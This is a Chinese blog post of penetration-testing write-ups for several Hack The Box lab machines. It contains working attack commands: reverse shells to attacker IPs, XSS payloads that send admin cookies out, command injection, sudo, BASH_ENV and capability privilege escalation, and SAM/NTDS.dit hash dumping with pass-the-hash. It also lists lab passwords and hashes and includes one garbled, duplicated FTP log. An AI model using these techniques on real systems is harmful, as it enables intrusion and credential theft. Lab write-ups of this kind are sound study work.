---
title: 渗透靶机-wp-长期更新
date: 2026-11-16 17:20:58
permalink: /2026/11/16/HTB-Practice/
redirect_from:
  - /2026/09/15/HTB-Practice/
cover: /images/11.JPG
description: "持续记录 Hack The Box 和maze.com 等靶机的练习过程，覆盖端口与服务枚举、Web 入口分析、凭据发现、权限提升和域环境学习。"
categories:
  - 渗透笔记
tags:

  - 渗透学习
  - fscan
  - nmap
  - cve
---

## 记录

### HTB-code

user

nmap扫描 `nmap 10.10.11.62 -sV -A`

发现开放了5000端口 访问发现是个在线执行python代码的网页

可以进行命令执行

`print(''.__class__.__base__.__subclasses__()[317]('ls /',shell=True,stdout=-1).communicate()[0].strip())`

然后直接在上层目录读到user.txt

`print(''.__class__.__base__.__subclasses__()[317]('cat ../user.txt',shell=True,stdout=-1).communicate()[0].strip())`

root

命令执行

```python
print(''.__class__.__base__.__subclasses__()[317]('ls *',shell=True,stdout=-1).communicate()[0].strip())
#b'app.pyinstance:\ndatabase.db\n\n__pycache__:\napp.cpython-38.pyc\n\nstatic:\ncss\n\ntemplates:\nabout.html\ncodes.html\nindex.html\nlogin.html\nregister.html' 
发现有instance下有database.db 读一下试试看
```

于是可以拿到 martin的hash加密后的密码  `3de6f30c4a09c27fc71932bfc68474be` 就是 `nafeelswordsmaster`

然后使用ssh登录 ssh martin@10.10.11.62 提示输入密码 输入就好了

输入`sudo -l` 回显 

```
martin@code:~$ sudo -l
Matching Defaults entries for martin on localhost:
    env_reset, mail_badpass, secure_path=/usr/local/sbin\:/usr/local/bin\:/usr/sbin\:/usr/bin\:/sbin\:/bin\:/snap/bin

User martin may run the following commands on localhost:
    (ALL : ALL) NOPASSWD: /usr/bin/backy.sh
```

backy.sh文件内容：

内容大概为三个功能：
1.输入检查，必须传入一个 JSON 文件路径（如 task.json），否则报错。检查文件是否存在。
2.路径过滤使用,jq 移除 directories_to_archive 中所有 ../（防止目录遍历攻击）。允许的路径范围限定在 /var/ 和 /home/。
3.路径权限检查,is_allowed_path() 函数检查路径是否以 /var/ 或 /home/ 开头（防止访问敏感路径如 /root/）。

```text
#!/bin/bash

if [[ $# -ne 1 ]]; then
    /usr/bin/echo "Usage: $0 <task.json>"
    exit 1
fi

json_file="$1"

if [[ ! -f "$json_file" ]]; then
    /usr/bin/echo "Error: File '$json_file' not found."
    exit 1
fi

allowed_paths=("/var/" "/home/")

updated_json=$(/usr/bin/jq '.directories_to_archive |= map(gsub("\\.\\./"; ""))' "$json_file")

/usr/bin/echo "$updated_json" > "$json_file"

directories_to_archive=$(/usr/bin/echo "$updated_json" | /usr/bin/jq -r '.directories_to_archive[]')

is_allowed_path() {
    local path="$1"
    for allowed_path in "${allowed_paths[@]}"; do
        if [[ "$path" == $allowed_path* ]]; then
            return 0
        fi
    done
    return 1
}

for dir in $directories_to_archive; do
    if ! is_allowed_path "$dir"; then
        /usr/bin/echo "Error: $dir is not allowed. Only directories under /var/ and /home/ are allowed."
        exit 1
    fi
done

/usr/bin/backy "$json_file"
```

task.json

其主要功能是过滤路径并检查允许的目录，先执行一下backy.sh，发现会生成一个压缩包

```json
{
        "destination": "/home/martin/backups/",
        "multiprocessing": true,
        "verbose_log": false,
        "directories_to_archive": [
                "/home/app-production/app"
        ],

        "exclude": [
                ".*"
        ]
}
```

做法：

将备份目录修改为/home/....//root  并且要删除exclude: [".*"]

为什么要删除？`exclude: [".*"]导致/root文件夹被完全排除`

```json
{
        "destination": "/home/martin/backups/",
        "multiprocessing": true,
        "verbose_log": false,
        "directories_to_archive": [
                "/home/....//root"
        ]
}
```

![image-20250424172649995](https://raw.githubusercontent.com/Sauy122/Sauy122.github.io/master/images/image-20250424172649995.png)

`sudo /usr/bin/backy.sh task.json`

![image-20250424172727484](https://raw.githubusercontent.com/Sauy122/Sauy122.github.io/master/images/image-20250424172727484.png)

执行`ls` 发现生成了压缩包 使用`tar -xjf code_home_.._root_2025_April.tar.bz2`

再ls 发现生成了root目录 进root目录读root.txt即可

![image-20250424172954271](https://raw.githubusercontent.com/Sauy122/Sauy122.github.io/master/images/image-20250424172954271.png)

HTB-Environment

惯例nmap先扫描10.10.11.67

`nmap 10.10.11.67 -sV -A` 没什么特别的 常见的22和80端口

直接访问 记得配host `echo "10.10.11.67 environment.htb" | sudo tee -a /etc/hosts `

访问后 进入网站界面 没发现什么特别的 也没有可以点的东西 上dirsearch扫描看看

![image-20250704201740169](https://raw.githubusercontent.com/Sauy122/Sauy122.github.io/master/images/image-20250704201740169.png)

扫出来登录路由 进去尝试登录 发现没什么用 抓包下登录界面 改下参数就出了报错界面 (这一步我是看wp才知道的 告诉我们要多试试)

user

![image-20250704202033818](https://raw.githubusercontent.com/Sauy122/Sauy122.github.io/master/images/image-20250704202033818.png)

```text
        $keep_loggedin = False;
    } elseif ($remember == 'True') {
        $keep_loggedin = True;
    }
    if($keep_loggedin !== False) {

    // TODO: Keep user logged in if he selects "Remember Me?"

    }
    if(App::environment() == "preprod") { //QOL: login directly as me in dev/local/preprod envs
        $request->session()->regenerate();
        $request->session()->put('user_id', 1);
        return redirect('/management/dashboard');
    }

    $user = User::where('email', $email)->first();
```

然后这里就有可以利用的点了

```
if(App::environment() == "preprod") {
    $request->session()->regenerate();
    $request->session()->put('user_id', 1);
    return redirect('/management/dashboard');
}
```

这一段代码意思是 :当运行环境为 `"preprod"` 时，直接把 session 中的 `user_id` 设置为 `1`，并重定向到后台(常常用于开发者想偷懒直接让自己登陆的) 所以如果我们想登录满足这个就好 

找到相关的CVE "https://github.com/Nyamort/CVE-2024-52301"

按照poc去打于是成功进入后台了！

![image-20250704204016471](https://raw.githubusercontent.com/Sauy122/Sauy122.github.io/master/images/image-20250704204016471.png)

在profile里找到一个上传文件的点

进行绕过 加GIF89a 以及后缀加一个.

![image-20250704210450791](https://raw.githubusercontent.com/Sauy122/Sauy122.github.io/master/images/image-20250704210450791.png)

![image-20250704210623797](https://raw.githubusercontent.com/Sauy122/Sauy122.github.io/master/images/image-20250704210623797.png)

上传文件成功！然后连接antsword 然后就可以拿到第一个flag了

root

然后其实最好的做法是反弹shell 接下来我们打root也方便

cmd=bash+-c+%27bash+-i+%3E%26+/dev/tcp/ip/1234+0%3E%261%27

![image-20250705154651917](https://raw.githubusercontent.com/Sauy122/Sauy122.github.io/master/images/image-20250705154651917.png)

反弹shell成功后切换到 /home/hish目录

发现了.gnupg目录 

此时www-data用户是没有权限对hish用户进行解密的，但是我们可以尝试复制hish用户的gpg私钥进行解密

```
.gnupg 是 GnuPG（GPG） 的配置与密钥目录，用于管理用户的加密密钥、配置文件、缓存等数据。
```

```
GPG 是 GNU 的 PGP 实现，主要用于：
加密/解密文件
签名文件/验证签名
生成/导入/管理加密密钥
```

首先把这个文件备份到其他目录

```
cp -r /home/hish/.gnupg/* /tmp/mygpg/
```

然后进入backup目录进行解密

```
gpg --homedir /tmp/mygpg --decrypt keyvault.gpg
```

```text
<up$ gpg --homedir /tmp/mygpg --decrypt keyvault.gpg
gpg: WARNING: unsafe permissions on homedir '/tmp/mygpg'
gpg: encrypted with 2048-bit RSA key, ID B755B0EDD6CFCFD3, created 2025-01-11
      "hish_ <hish@environment.htb>"
PAYPAL.COM -> Ihaves0meMon$yhere123
ENVIRONMENT.HTB -> marineSPm@ster!!
FACEBOOK.COM -> summerSunnyB3ACH!!
```

![image-20250705162041132](https://raw.githubusercontent.com/Sauy122/Sauy122.github.io/master/images/image-20250705162041132.png)

然后按照hish用户登录 

登陆过后 sudo -l得到

```
Matching Defaults entries for hish on environment:
    env_reset, mail_badpass, secure_path=/usr/local/sbin\:/usr/local/bin\:/usr/sbin\:/usr/bin\:/sbin\:/bin, env_keep+="ENV BASH_ENV", use_pty

User hish may run the following commands on environment:
    (ALL) /usr/bin/systeminfo
```

`env_keep+="ENV BASH_ENV"`
 允许设置 `BASH_ENV` 环境变量，即允许通过该变量劫持 bash 启动时执行的脚本。

`User hish may run the following commands:`
 可以使用 `sudo` 运行 `/usr/bin/systeminfo`（以 root 权限）

```
用 sudo 执行一个 bash 脚本（systeminfo），而 bash 会自动加载你用 BASH_ENV 注入的恶意脚本，从而实现以 root 权限执行任意命令！
```

使用命令

```
echo 'exec /bin/bash' > /tmp/exploit.sh
sudo BASH_ENV=/tmp/exploit.sh /usr/bin/systeminfo
//输入marineSPm@ster!!
```

即可成功登录

![image-20250705173217262](https://raw.githubusercontent.com/Sauy122/Sauy122.github.io/master/images/image-20250705173217262.png)

### HTB-Cat

还是nmap先扫描 正常开放22和80端口 配个host先

```
echo "10.10.11.53 cat.htb" | sudo tee -a /etc/hosts
```

访问是个网站 有注册点 登陆进去找到一个可以文件上传的点 尝试了下发现没有可利用的点 因为是白名单 只能传图片

于是dirsearch继续信息收集 结果扫出来一堆.git的目录

![image-20250705205553612](https://raw.githubusercontent.com/Sauy122/Sauy122.github.io/master/images/image-20250705205553612.png)

user

使用Githack获取源代码

![image-20250705212059120](https://raw.githubusercontent.com/Sauy122/Sauy122.github.io/master/images/image-20250705212059120.png)

然后开始审计吧 有很多个php文件

但是其实跟我现在做的网站有关的只有部分 剩下的比如admim.php accept_cat.php 等 我们暂时在网站中还没见到 但是你审计这些代码后就会发现 这个网站还有一个admin的存在并且使用session来验证是否为admin 当你上传你的猫儿资料过后 admin会来查看 它可以进行查看 接收 拒绝的操作(对应三个php代码)

所以我们很容易联想到xss的一类攻击手法 窃取管理员cookie伪造其登录

![image-20250706152119123](https://raw.githubusercontent.com/Sauy122/Sauy122.github.io/master/images/image-20250706152119123.png)

这里审计出大概存在xss 去这六个东西对应的php文件 最终锁定了注入点在登录框

注册帐号为`<img src=x onerror="document.location='http://10.10.14.58/?cookie='+document.cookie" />` 密码随便

![image-20250706165006524](https://raw.githubusercontent.com/Sauy122/Sauy122.github.io/master/images/image-20250706165006524.png)

进入上传猫咪资料的界面上传 同时开启监听 `python3 -m http.server 80`

![image-20250706165042686](https://raw.githubusercontent.com/Sauy122/Sauy122.github.io/master/images/image-20250706165042686.png)

成功拿到admin的cookie！

![image-20250706165110782](https://raw.githubusercontent.com/Sauy122/Sauy122.github.io/master/images/image-20250706165110782.png)

修改cookie后成功进入admin页面

![image-20250706165152976](https://raw.githubusercontent.com/Sauy122/Sauy122.github.io/master/images/image-20250706165152976.png)

抓包![image-20250706165252040](https://raw.githubusercontent.com/Sauy122/Sauy122.github.io/master/images/image-20250706165252040.png)

这里有sql注入漏洞 使用sqlmap进行注入

将reqeust保存为1.txt 然后使用sqlmap注入得到数据库

```
sqlmap -r request.txt -p catName --dbms sqlite --level 5 --risk 3 --tables --threads 10 --batch
sqlmap -r request.txt -p catName --dbms sqlite --level 5 --risk 3 -T users --dump --threads 10 --batch
```

![image-20250706172603435](https://raw.githubusercontent.com/Sauy122/Sauy122.github.io/master/images/image-20250706172603435.png)

由源码知道使用axel登录 但是这个密码我没办法破解 尝试后rosa的密码可以知道 **ac369922d560f17d6eeb8b2c7dec498c:soyunaprincesarosa**

登录到这个用户 但是我们的核心目的还是登录axel 想办法拿到他的密码

![image-20250706180434815](https://raw.githubusercontent.com/Sauy122/Sauy122.github.io/master/images/image-20250706180434815.png)

发现`rosa` 还属于 `adm` 组（GID 4），通常用于系统日志访问权限。我们去看看日志吧

日志一般在/var/log下 然后成功找到密码

![image-20250706180903108](https://raw.githubusercontent.com/Sauy122/Sauy122.github.io/master/images/image-20250706180903108.png)

使用ssh登录axel即可 然后在目录下找到user.txt成功读取

root

登录axel的时有![image-20250706182729531](https://raw.githubusercontent.com/Sauy122/Sauy122.github.io/master/images/image-20250706182729531.png)

说我有邮件 那就去看看什么邮件

### HTB-Cap

首先扫描发现开放 22 21 80端口

```
┌──(kali㉿kali)-[~/Desktop]
└─$ nmap 10.10.10.245   
sh: warning: setlocale: LC_ALL: cannot change locale (en_US.UTF-8): No such file or directory
Starting Nmap 7.95 ( https://nmap.org ) at 2026-01-04 01:40 EST
Nmap scan report for cap.htb (10.10.10.245)
Host is up (0.28s latency).
Not shown: 997 closed tcp ports (reset)
PORT   STATE SERVICE
21/tcp open  ftp
22/tcp open  ssh
80/tcp open  http

Nmap done: 1 IP address (1 host up) scanned in 21.24 seconds
```

访问web界面 发现是Colorlib 这个是wordpress的一个插件 本来我以为考的是wp的漏洞 搜寻和使用wpscan扫了一下 没有什么发现

看网站吧 

他有一个下载功能 可以下载流量包 流量包下载是有编号的 现在就考察平常的渗透能力 发现/data/<id>下载的是对应编号的流量包 那么我们尝试/data/0 果然下载下来一个流量包 查看发现 http和ftp流量 刚好前面对应开了ftp的21端口

可以得到帐号和密码

```
nathan
Buck3tH4TF0RM3!
```

user

ftp登录

```
┌──(kali㉿kali)-[~/Desktop]
└─$ ftp cap.htb
Connected to cap.htb.
220 (vsFTPd 3.0.3)
Name (cap.htb:kali): nathan
331 Please specify the password.
Password: 
230 Login successful.
Remote system type is UNIX.
Using binary mode to transfer files.
ftp> dir
229 Entering Extended Passive Mode (|||47686|)
150 Here comes the directory listing.
-r--------    1 1001     1001           33 Jan 04 02:37 user.txt
226 Directory send OK.
ftp> get user.txt
local: user.txt remote: user.txt
229 Entering Extended Passive Mode (|||37352|)
150 Opening BINARY mode data connection for user.txt (33 bytes).
100% |***************************************************************************************************************************|    33      555.62 KiB/s    00:00 ETA
226 Transfer complete.
33 bytes received in 00:00 (0.11 KiB/s)xxxxxxxxxx ftp cap.htb┌──(kali㉿kali)-[~/Desktop]└─$ ftp cap.htbConnected to cap.htb.220 (vsFTPd 3.0.3)Name (cap.htb:kali): nathan331 Please specify the password.Password: 230 Login successful.Remote system type is UNIX.Using binary mode to transfer files.ftp> dir229 Entering Extended Passive Mode (|||47686|)150 Here comes the directory listing.drwxrwxr-x    4 1001     1001         4096 Jan 04 06:13 CVE-2021-4034-main-rw-rw-r--    1 1001     1001         6457 Jan 04 06:11 CVE-2021-4034-main.zip-rwxrwxrwx    1 1001     1001       975444 Jan 04 06:25 linpeas.shdrwxr-xr-x    3 1001     1001         4096 Jan 04 06:10 snap-r--------    1 1001     1001           33 Jan 04 02:37 user.txt226 Directory send OK.ftp> get user.txtlocal: user.txt remote: user.txt229 Entering Extended Passive Mode (|||37352|)150 Opening BINARY mode data connection for user.txt (33 bytes).100% |***************************************************************************************************************************|    33      555.62 KiB/s    00:00 ETA226 Transfer complete.33 bytes received in 00:00 (0.11 KiB/s)
```

即可拿到第一个flag

root

ssh登录

```
ssh nathan@cap.htb
```

这里需要提权 首先我使用的是

```
find / -perm -u=s -type f 2>/dev/null
```

没找到什么有用的 这时候可以使用 linpeas.sh

这是收集linux机器信息的一个工具

使用curl下载即可

```
chmod 777 linpeas.sh
./linpeas.sh
```

就可以找到

```
Files with capabilities (limited to 50):
/usr/bin/python3.8 = cap_setuid,cap_net_bind_service+eip
/usr/bin/ping = cap_net_raw+ep
/usr/bin/traceroute6.iputils = cap_net_raw+ep
/usr/bin/mtr-packet = cap_net_raw+ep
/usr/lib/x86_64-linux-gnu/gstreamer1.0/gstreamer-1.0/gst-ptp-helper = cap_net_bind_service,cap_net_admin+ep
```

**/usr/bin/python3.8 = cap_setuid,cap_net_bind_service+eip**

**cap_setuid**：允许程序**修改用户ID**

这意味着 Python 可以调用 `setuid()` 系统调用 普通用户可以运行 Python 脚本将自己变成 root

```
import os
os.setuid(0)
os.system("/bin/bash")
```

即可提权

### FACTS

信息收集

nmap全端口扫描

```
nmap -p- <目标IP>
```

```
┌──(kali㉿kali)-[~/Desktop]
└─$ nmap -A -T4 10.129.1.62
sh: warning: setlocale: LC_ALL: cannot change locale (en_US.UTF-8): No such file or directory
Starting Nmap 7.95 ( https://nmap.org ) at 2026-02-18 03:35 EST
Nmap scan report for facts.htb (10.129.1.62)
Host is up (0.76s latency).
Not shown: 998 closed tcp ports (reset)
PORT   STATE SERVICE VERSION
22/tcp open  ssh     OpenSSH 9.9p1 Ubuntu 3ubuntu3.2 (Ubuntu Linux; protocol 2.0)
| ssh-hostkey: 
|   256 4d:d7:b2:8c:d4:df:57:9c:a4:2f:df:c6:e3:01:29:89 (ECDSA)
|_  256 a3:ad:6b:2f:4a:bf:6f:48:ac:81:b9:45:3f:de:fb:87 (ED25519)
80/tcp open  http    nginx 1.26.3 (Ubuntu)
|_http-server-header: nginx/1.26.3 (Ubuntu)
|_http-title: facts
Device type: general purpose
Running: Linux 4.X|5.X
OS CPE: cpe:/o:linux:linux_kernel:4 cpe:/o:linux:linux_kernel:5
OS details: Linux 4.15 - 5.19
Network Distance: 2 hops
Service Info: OS: Linux; CPE: cpe:/o:linux:linux_kernel

TRACEROUTE (using port 111/tcp)
HOP RTT       ADDRESS
1   869.74 ms 10.10.16.1
2   415.16 ms facts.htb (10.129.1.62)

OS and Service detection performed. Please report any incorrect results at https://nmap.org/submit/ .
Nmap done: 1 IP address (1 host up) scanned in 49.14 seconds
```

然后配置下/etc/hosts 

```
echo "10.129.1.62 facts.htb" | sudo tee -a /etc/hosts
```

进去dirsearch扫描下路径

发现服务器配置了404界面 于是排除掉404界面

```
dirsearch -u "http://facts.htb/" -x 404 
```

进去看指纹发现特征cms并且是version 2.9

```
https://github.com/d3vn0mi/cve-2025-2304-poc
```

可以提升权限

在setting发现aws相关凭证

使用awscli连接

```
aws configure
```

### **HTB-Imagery**

nmap扫描发现了 8000和22端口

8000端口运行着一个web服务 是一个画廊 有登录系统，进去可以进行上传图片和编辑图片 随便登录一个账号 上传图片 我发现自己传不了图片可能是我靶机比较卡的原因吧

还有一个提交bug的功能 这样发现管理员会来看 这里就测试了一下xss

```
<img src=1 onerror="document.location='http://10.10.14.53/c/'+document.cookie"></img>"
```

可以收到管理员的session 直接带上session访问 出现了admin panel

admin panel存在一个下载功能点 这里测试了一下 存在任意文件读取 

```
%2f..%2f..%2f..%2f..%2fetc%2fpasswd
```

能够成功被读取 尝试读取/proc/self/envrion /proc/self/cmdline等linux敏感文件

在/proc/self/cmdlin读到当前目录是 `/home/web/web/`

可以读取到以下文件

```
/home/web/web/app.py
/home/web/web/config.py
/home/web/web/utils.py
/home/web/web/db.json
```

在db.json里读到

```json
{
    "users": [
        {
            "username": "admin@imagery.htb",
            "password": "5d9c1d507a3f76af1e5c97a3ad1eaa31",
            "isAdmin": true,
            "displayId": "a1b2c3d4",
            "login_attempts": 0,
            "isTestuser": false,
            "failed_login_attempts": 0,
            "locked_until": null
        },
        {
            "username": "testuser@imagery.htb",
            "password": "2c65c8d7bfbca32a3ed42596192384f6",
            "isAdmin": false,
            "displayId": "e5f6g7h8",
            "login_attempts": 0,
            "isTestuser": true,
            "failed_login_attempts": 0,
            "locked_until": null
        }
    ],
    "images": [],
    "image_collections": [
        {
            "name": "My Images"
        },
        {
            "name": "Unsorted"
        },
        {
            "name": "Converted"
        },
        {
            "name": "Transformed"
        }
    ],
    "bug_reports": []
}
```

两个账户的密码hash

testuser的hash可以被破解

```
2c65c8d7bfbca32a3ed42596192384f6
iambatman
```

使用此帐号登录发现多了mange group功能以及可以对图像进行edit操作

结合之前的源码 发现他就是有可以对图片进行编译的工具 抓下选用crop转换的包

包里有一个json格式 传入参数有x y width height

在这尝试命令注入

```
"params":{"x":"8;bash -c '/bin/bash -i >& /dev/tcp/10.10.14.53/4444 0>&1' #","y":0,"width":320,"height":320}
```

成功获取到了shell

发现home目录下有两个用户 一个mark一个web

我们肯定要登录到mark 在计划任务里发现了一个`0 5 * * 1 tar -zcf /var/backups/home.tgz /home/`

把这个压缩包down下来发现是使用了aes算法加密的

使用这个项目解密 https://github.com/marcobellaccini/pyAesCrypt.git

得到密码 `bestfriends`

然后得到一个新的db.json 里面有mark用户的密码hash

```
supersmash
```

```
su mark
python3 -c 'import pty; pty.spawn("/bin/bash")'
```

然后就可以读取user.txt了

root

sudo -l

发现`(ALL) NOPASSWD: /usr/local/bin/charcol`

```bash
sudo /usr/local/bin/charcol	
```

清除原来的密码

```
sudo /usr/local/bin/charcol -R
sudo /usr/local/bin/charcol shell
auto add --schedule "* * * * *" --command "/bin/bash -c 'chmod u+s /bin/bash'" --name "pwn"
```

等定时任务触发 你就是root了

```
bash -p
```

### **HTB-DAV**

### HTB-BABY

nmap扫描

```
PORT     STATE SERVICE
53/tcp   open  domain
88/tcp   open  kerberos-sec
135/tcp  open  msrpc
139/tcp  open  netbios-ssn
389/tcp  open  ldap
593/tcp  open  http-rpc-epmap
636/tcp  open  ldapssl
3268/tcp open  globalcatLDAP
3269/tcp open  globalcatLDAPssl
5985/tcp open  wsman
```

查询下域名

```
nxc smb 10.129.231.50
```

```
┌──(kali㉿kali)-[~/Desktop]
└─$ nxc smb 10.129.231.50
SMB         10.129.231.50   445    BABYDC           [*] Windows Server 2022 Build 20348 x64 (name:BABYDC) (domain:baby.vl) (signing:True) (SMBv1:False)
```

ladp开了 使用idapsearch匿名查询下域内数据

```
ldapsearch -x -H ldap://10.129.231.50 -b "dc=baby,dc=vl" "(objectClass=user)" sAMAccountName description
```

得到

```
┌──(kali㉿kali)-[~/Desktop/TOOLS]
└─$ ldapsearch -x -H ldap://10.129.231.50 -b "dc=baby,dc=vl" "(objectClass=user)" sAMAccountName description
# extended LDIF
#
# LDAPv3
# base <dc=baby,dc=vl> with scope subtree
# filter: (objectClass=user)
# requesting: sAMAccountName description 
#

# Guest, Users, baby.vl
dn: CN=Guest,CN=Users,DC=baby,DC=vl
description: Built-in account for guest access to the computer/domain
sAMAccountName: Guest

# Jacqueline Barnett, dev, baby.vl
dn: CN=Jacqueline Barnett,OU=dev,DC=baby,DC=vl
sAMAccountName: Jacqueline.Barnett

# Ashley Webb, dev, baby.vl
dn: CN=Ashley Webb,OU=dev,DC=baby,DC=vl
sAMAccountName: Ashley.Webb

# Hugh George, dev, baby.vl
dn: CN=Hugh George,OU=dev,DC=baby,DC=vl
sAMAccountName: Hugh.George

# Leonard Dyer, dev, baby.vl
dn: CN=Leonard Dyer,OU=dev,DC=baby,DC=vl
sAMAccountName: Leonard.Dyer

# Connor Wilkinson, it, baby.vl
dn: CN=Connor Wilkinson,OU=it,DC=baby,DC=vl
sAMAccountName: Connor.Wilkinson

# Joseph Hughes, it, baby.vl
dn: CN=Joseph Hughes,OU=it,DC=baby,DC=vl
sAMAccountName: Joseph.Hughes

# Kerry Wilson, it, baby.vl
dn: CN=Kerry Wilson,OU=it,DC=baby,DC=vl
sAMAccountName: Kerry.Wilson

# Teresa Bell, it, baby.vl
dn: CN=Teresa Bell,OU=it,DC=baby,DC=vl
description: Set initial password to BabyStart123!
sAMAccountName: Teresa.Bell

# search reference
ref: ldap://ForestDnsZones.baby.vl/DC=ForestDnsZones,DC=baby,DC=vl

# search reference
ref: ldap://DomainDnsZones.baby.vl/DC=DomainDnsZones,DC=baby,DC=vl

# search reference
ref: ldap://baby.vl/CN=Configuration,DC=baby,DC=vl

# search result
search: 2
result: 0 Success

# numResponses: 13
# numEntries: 9
# numReferences: 3
```

在Teresa看到描述里写 `Set initial password to BabyStart123!`

加上开了88 Kerberos协议 尝试使用密码喷洒

user.txt是我们收集到的域内用户名

```
Guest
Jacqueline.Barnett
Ashley.Webb
Hugh.George
Leonard.Dyer
Connor.Wilkinson
Joseph.Hughes
Kerry.Wilson
Teresa.Bell
Ian.Walker
Caroline.Robinson
```

密码喷洒

```
nxc ldap baby.vl -u users.txt -p 'BabyStart123!'
```

对应账号是caroline.robinson 但是提示必须改密码 于是我们修改密码

```
smbpasswd -U BABY/caroline.robinson -r baby.vl #NewPass123!
```

提权

执行whoami /priv 命令

发现开启了SeBackupPrivilege和SeRestorePrivilege

```
SeBackupPrivilege：绕过文件权限，备份任何文件（包括 SAM、NTDS.dit）
SeRestorePrivilege：绕过文件权限，还原 / 覆盖任何文件（替换系统服务、写注册表）
```

如果开启了某些配置我们该如何做呢

```
这里也就是渗透黄金特权
 
1. SeDebugPrivilege（调试特权）
作用：允许调试任意进程（包括系统进程 lsass.exe）
渗透价值：
直接用 mimikatz 抓取 lsass 内存中的明文密码 / NTLM 哈希
拿到本地管理员、域管理员密码
一句话：有它 = 基本能直接拿密码
 
2. SeBackupPrivilege + SeRestorePrivilege（备份 / 还原特权）
作用：
SeBackupPrivilege：绕过文件权限，备份任何文件（包括 SAM、NTDS.dit）
SeRestorePrivilege：绕过文件权限，还原 / 覆盖任何文件（替换系统服务、写注册表）
渗透价值：
直接备份 SAM + SYSTEM → 拿本地管理员哈希
直接备份 NTDS.dit + SYSTEM → 拿整个域的所有用户哈希
替换系统服务 → 提权到 SYSTEM
一句话：有它 = 能拿系统 / 域的 “密码总库”
 
3. SeImpersonatePrivilege（模拟特权）
作用：允许模拟其他用户身份执行操作
渗透价值：
配合 JuicyPotato / PrintSpoofer 等工具 → 直接提权到 SYSTEM
模拟高权限用户执行命令、访问资源
一句话：有它 = 土豆 / 南瓜提权套餐直接上
 
4. SeTakeOwnershipPrivilege（获取所有权特权）
作用：夺取任意文件 / 注册表项的所有权
渗透价值：
夺取 C:\Windows\System32\config 等关键目录所有权 → 读写 SAM、SYSTEM
夺取注册表项 → 修改系统配置、后门
一句话：有它 = 能 “抢” 系统核心资源的控制权
```

那么这样我们可以通过备份sam和system文件拿到管理员的NTLM哈希

```
NTLM哈希 是存储在 Windows 数据库（如 SAM 或 ntds.dit）中的密码静态哈希。它不需要破解成明文。只要你拿到了这个哈希，你就可以直接通过 Pass-the-Hash (PTH) 攻击登录系统。
```

NTLM（New Technology LAN Manager）工作的原理:

```
1.首先客户端告诉服务器我要和你通信 

2.服务器发回一个随机字符串（Nonce）

3.kali使用NTLM哈希对这个Nonce进行加密，发回给服务器，服务器用存着的hash也会对Nonce进行一样的加密，如果一样，就身份验证成功。
```

于是我们备份sam和system获取NTLM哈希

```
reg save hklm\system .\system
reg save hklm\sam .\sam
```

使用sam和system得到NTLM的hash

```
impacket-secretsdump -sam sam -system system LOCAL
```

```
Administrator:500:aad3b435b51404eeaad3b435b51404ee:8d992faed38128ae85e95fa35868bb43:::
Guest:501:aad3b435b51404eeaad3b435b51404ee:31d6cfe0d16ae931b73c59d7e0c089c0:::
DefaultAccount:503:aad3b435b51404eeaad3b435b51404ee:31d6cfe0d16ae931b73c59d7e0c089c0:::
```

使用imp

```
evil-winrm -i 10.129.231.50 -u 'Administrator' -H 8d992faed38128ae85e95fa35868bb43
impacket-wmiexec -hashes :8d992faed38128ae85e95fa35868bb43 Administrator@10.129.234.71
```

使用hash传递攻击没法成功登录成功

```
┌──(kali㉿kali)-[~/Desktop]
└─$ evil-winrm -i 10.129.234.71 -u 'Administrator' -H 8d992faed38128ae85e95fa35868bb43
                                        
Evil-WinRM shell v3.7
                                        
Warning: Remote path completions is disabled due to ruby limitation: undefined method `quoting_detection_proc' for module Reline
                                        
Data: For more information, check Evil-WinRM GitHub: https://github.com/Hackplayers/evil-winrm#Remote-path-completion
                                        
Info: Establishing connection to remote endpoint
                                        
Error: An error of type WinRM::WinRMAuthorizationError happened, message is WinRM::WinRMAuthorizationError
                                        
Error: Exiting with code 1
```

```
┌──(kali㉿kali)-[~/Desktop]
└─$ impacket-wmiexec -hashes :8d992faed38128ae85e95fa35868bb43 Administrator@10.129.234.71
/bin/sh: warning: setlocale: LC_ALL: cannot change locale (en_US.UTF-8): No such file or directory
Impacket v0.12.0 - Copyright Fortra, LLC and its affiliated companies 

[-] SMB SessionError: code: 0xc000006d - STATUS_LOGON_FAILURE - The attempted logon is invalid. This is either due to a bad username or authentication information.
```

这里写的就是尝试获取域控里的hash NTDS.dit

这个文件里有该域内所有账号、所有计算机以及最重要的——所有用户密码的哈希值。

```
impacket-secretsdump -ntds ntds.dit -system system LOCAL
```

文件被锁定，我们无法直接复制，于是使用diskshadow来创建当前硬盘的副本

在kali里面创建一个backup.txt

```
set verbose on
set context persistent nowriters
set metadata C:\Windows\Temp\sauy.cab
add volume c: alias sauy
create
expose %sauy% e:
```

再使用`unix2dos backup.txt` 转换成windows能够识别的格式

回到Evil-WinRM的终端 输入 `upload backup.txt` 然后`diskshadow /s backup.txt`

再把副本里的NTDS.dit放到当前目录下

```
robocopy /b E:\Windows\NTDS . ntds.dit
```

然后dir 看到了我们想要的文件 直接下载即可

拿到文件后开始解密

```
    impacket-secretsdump -ntds ntds.dit -system system LOCAL
```

得到域控hash

```
evil-winrm -i 10.129.234.71 -u Administrator -H ee4457ae59f1e3fbd764e33d9cef123d
```

提权成功！！！！

补充:

**哈希传递攻击**

常常用于横向去攻击域内其他机子

**工作组环境，必须是administrator用户**

```
哈希传递攻击是基于NTLM认证的一种攻击方式。哈希传递攻击的利用前提是我们获得了某个用户的密码哈希值，但是解不开明文。这时我们可以利用NTLM认证的一种缺陷，利用用户的密码哈希值来进行NTLM认证。在域环境中，大量计算机在安装时会使用相同的本地管理员账号和密码。因此，如果计算机的本地管理员账号密码相同，攻击者就能使用哈希传递攻击登录内网中的其他机器。
```

- 只能是域管理员组内用户(可以是域管理员组内非administrator用户)的哈希值才能进行哈希传递攻击，攻击成功后，可以访问域内任何一台机器。

### **HTB-Delegate**

nmap扫描查看端口

```text
Starting Nmap 7.95 ( https://nmap.org ) at 2026-03-16 13:14 CST
Nmap scan report for 10.129.234.69
Host is up (0.27s latency).
Not shown: 987 filtered tcp ports (no-response)
PORT     STATE SERVICE
53/tcp   open  domain
88/tcp   open  kerberos-sec
135/tcp  open  msrpc
139/tcp  open  netbios-ssn
389/tcp  open  ldap
445/tcp  open  microsoft-ds
464/tcp  open  kpasswd5
593/tcp  open  http-rpc-epmap
636/tcp  open  ldapssl
3268/tcp open  globalcatLDAP
3269/tcp open  globalcatLDAPssl
3389/tcp open  ms-wbt-server
5985/tcp open  wsman

Nmap done: 1 IP address (1 host up) scanned in 13.54 seconds
```

nxc查看域名

```
